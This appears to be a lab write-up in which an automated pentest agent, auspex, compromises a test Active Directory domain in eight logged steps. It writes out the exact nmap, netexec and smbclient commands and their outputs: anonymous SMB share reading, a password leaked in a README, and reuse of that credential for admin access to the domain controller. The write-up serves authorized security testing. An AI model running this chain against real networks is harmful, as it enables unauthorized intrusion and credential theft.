# THE CHAIN — eng-2026-0516-ad-v32

A step-by-step walkthrough of the eight canonical actions that took auspex
from cold-start reconnaissance to a domain-controller flag in 4 minutes 29
seconds. Every quoted output and every HMAC below is drawn verbatim from
`chain.jsonl`. Sequence numbers refer to entries in that file.

---

## Step 1 — Domain-controller fingerprint

- **Invocation:** `nmap -sV -sC -Pn -oN nmap_10_20_0_10.txt 10.20.0.10`
- **Chain entry:** sequence 3, `2026-05-16T15:50:49.802978Z`, HMAC `676ce1dabe768933…`
- **What it produced:** 21 service findings on the DC, including 53/tcp `domain (Simple DNS Plus)`, 88/tcp `kerberos-sec`, 135/tcp `msrpc`, 389/tcp `ldap`, 445/tcp `microsoft-ds`, 464/tcp `kpasswd5`, 593/tcp, 3268/tcp `globalcatLDAP`, 3389/tcp `ms-wbt-server`.
- **Why it was the right next move:** The standard service-version sweep gives the planner a complete attack surface for `10.20.0.10` in one call and confirms the host is in fact a Windows DC (LDAP + Kerberos + msrpc + RDP), focusing all subsequent steps.

## Step 2 — Web-host fingerprint

- **Invocation:** `nmap -sV -sC -Pn -oN nmap_10_30_0_191.txt 10.30.0.191`
- **Chain entry:** sequence 27, `2026-05-16T15:50:55.910699Z`, HMAC `abcccc631a26bd17…`
- **What it produced:** nginx/1.24.0 on 80/tcp; SSH on 22/tcp; no other open ports.
- **Why it was the right next move:** Parallel reconnaissance against the second declared target. Cheap, non-credentialed, gives the planner a second beachhead candidate before committing to credentialed action.

## Step 3 — File-server fingerprint

- **Invocation:** `nmap -sV -sC -Pn -oN nmap_10_30_0_128.txt 10.30.0.128`
- **Chain entry:** sequence 36, `2026-05-16T15:51:07.010942Z`, HMAC `a18d9148730a5697…`
- **What it produced:** Samba (Ubuntu) on 139/tcp + 445/tcp, banner `ad-file server (Samba, Ubuntu)`; SSH on 22/tcp.
- **Why it was the right next move:** Identifies the third asset as a Linux/Samba member server, not a DC — a strong candidate for null-session SMB enumeration without burning any credential the agent did not yet have.

## Step 4 — DC user enumeration

- **Invocation:** `netexec smb 10.20.0.10 --users`
- **Chain entry:** sequence 47, `2026-05-16T15:51:07.581484Z`, HMAC `e894438e96caea7e…`
- **What it produced:** Account list including `svc_sql`, `svc_backup`, and standard service accounts in `example.local`.
- **Why it was the right next move:** Confirms the domain name (`example.local`) and yields a target list of service accounts to spray against once credentials become available. The 13-check signed-policy gate (visible in the preceding `check_result` entries) cleared the call before it ran.

## Step 5 — File-server share enumeration

- **Invocation:** `netexec smb 10.30.0.128 --shares`
- **Chain entry:** sequence 51, `2026-05-16T15:51:08.079139Z`, HMAC `d32ceeae75379452…`
- **What it produced:** Registered finding `smb_signing_disabled` (sequence 53, HMAC `721800305dc5699d…`) — SMB signing off, anonymous share listing possible.
- **Why it was the right next move:** Establishes that `10.30.0.128` allows pre-authentication share queries, unlocking the null-session path used in step 6.

## Step 6 — Confirm `public` share is null-readable

- **Invocation:** `smbclient -L //10.30.0.128 -N`
- **Chain entry:** sequence 101, `2026-05-16T15:54:07.963679Z`, HMAC `b4069187baa7a257…`
- **What it produced (verbatim, from sequence 102 `shell_exec_output`):**
  ```
  Sharename       Type      Comment
  ---------       ----      -------
  print$          Disk      Printer Drivers
  public          Disk
  finance         Disk
  IPC$            IPC       IPC Service (ad-file server (Samba, Ubuntu))
  SMB1 disabled -- no workgroup available
  ```
- **Why it was the right next move:** The strategist's LIST-THEN-READ forcing function blocked the agent from blind-reading files. Listing first surfaces `public` and `finance` as discrete targets and shows `public` is anonymously accessible (no `NT_STATUS_ACCESS_DENIED`).

## Step 7 — Read README.txt from `public` (the credential leak)

- **Invocation:** `smbclient //10.30.0.128/public -N -c 'get README.txt -'`
- **Chain entry:** sequence 105, `2026-05-16T15:54:07.981290Z`, HMAC `ebd59ff616dfbaa6…`
- **What it produced (verbatim, from sequence 106 `shell_exec_output`):**
  ```
  ad-file PUBLIC share.

  Quarterly migration notes:
    - Service accounts (svc_backup, svc_sql) migrated from on-prem AD
      to the new example.local domain on dc.example.local (10.20.0.10).
    - All migrated service accounts share the same temporary password
      pending password-rotation policy enforcement: Summer2025!
    - Finance team file dump is on this server in the //ad-file/finance
      share (read-restricted to svc_backup).

  For ops contact: it-help@example.local
  ```
- **Why it was the right next move:** This is the load-bearing pivot. A single anonymous SMB read on a non-domain Linux host yields a domain-wide service-account password (T1552.001 — Credentials in Files). Every later action is built on this single piece of evidence.

## Step 8 — Validate the credential against the DC, then retrieve flag.txt

- **Invocation A (auth-check):** `netexec smb 10.20.0.10 -u svc_sql -p 'Summer2025!'`
  - **Chain entry:** sequence 114, `2026-05-16T15:54:36.456732Z`, HMAC `a41785a7aedcd78c…`
  - **What it produced:** Findings `valid_credential` (sequence 116, HMAC `22f5f623e79e2e2f…`, asset `svc_sql@example.local`) and `admin_session` (sequence 117, HMAC `1919a6d03be962f5…`, asset `(Pwn3d!)`). `svc_sql` is local-admin on the DC.

- **Invocation B (share enumeration with creds):** `netexec smb 10.20.0.10 -u svc_sql -p 'Summer2025!' --shares`
  - **Chain entry:** sequence 136, `2026-05-16T15:55:07.343187Z`, HMAC `1f1da231ffc3c858…`
  - **What it produced:** `share_writable` findings for `ADMIN$`, `admin-share`, `C$`, `NETLOGON`, `SYSVOL` (sequences 140–144), plus `share_readable` `IPC$` (sequence 145).

- **Invocation C (flag retrieval):** `smbclient //10.20.0.10/admin-share -U 'svc_sql%Summer2025!' -c 'get flag.txt -'`
  - **Chain entry:** sequence 148, `2026-05-16T15:55:07.448637Z`, HMAC `c6efe018e93c1604…`
  - **What it produced (verbatim, from sequence 149 `shell_exec_output`):** `HTB{ausp3x_0wn3d_ex4mple_l0cal_via_kerb3r04st_2026}`
  - **Capture finding:** sequence 150, `2026-05-16T15:55:07.451500Z`, HMAC `348191611e10680c…`, `finding_source: direct_stdout`.

- **Why it was the right next move:** The agent did not pivot through Kerberoast even though it tried (sequences 124 and 153 — both returned no roastable accounts). With a valid privileged credential already in hand, the shortest path to `flag.txt` was a direct `smbclient` GET against the writable `admin-share`. The pre-fetch share enumeration (Invocation B) confirms the path exists before the read, so no time is wasted on a blind `get` against a non-existent share.

---

## Total elapsed

15:50:38.677773Z → 15:55:07.929683Z = **4 minutes 29 seconds, 20 tool calls**, 160 audited entries, signed-policy clean across the board.
